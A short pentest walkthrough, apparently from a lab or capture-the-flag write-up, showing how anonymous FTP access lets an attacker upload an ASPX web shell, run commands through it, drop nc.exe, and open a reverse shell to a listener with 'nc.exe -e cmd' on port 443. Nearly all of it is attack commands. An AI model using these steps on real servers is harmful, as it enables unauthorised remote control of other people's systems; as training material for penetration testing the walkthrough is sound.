---
icon: folder-open
---

# FTP - Reverse shell and web shell attack

## **Exploitation - Reverse Shell via FTP**

### **Upload an ASPX web shell**

Use an existing web shell, **`cmd.aspx`**, from SecLists:

```bash
locate cmd.aspx
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Then we import it to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put aspx_cmd.aspx
```

We access the web shell via the HTTP server and execute commands, for example:

```bash
ipconfig
```

<figure><img src="../../.gitbook/assets/image (2516).png" alt=""><figcaption></figcaption></figure>

### **Upload the `nc.exe` binary for a reverse shell**

We download **`nc.exe`** from SecLists:

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Then, we add it to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put nc.exe
```

From the web shell, locate **`nc.exe`** on the target server:

```powershell
dir /s C:\nc.exe
```

### **Set up the reverse shell**

<figure><img src="../../.gitbook/assets/image (2517).png" alt=""><figcaption></figcaption></figure>

**Listen on port 443:**

Set up an `nc` listener on port 443:

```bash
rlwrap nc -nvlp 443
```

From the target machine, we execute the following command via the web shell:

```powershell
C:\inetpub\wwwroot\nc.exe -e cmd 10.10.14.26 443
```

<figure><img src="../../.gitbook/assets/image (2518).png" alt=""><figcaption></figcaption></figure>
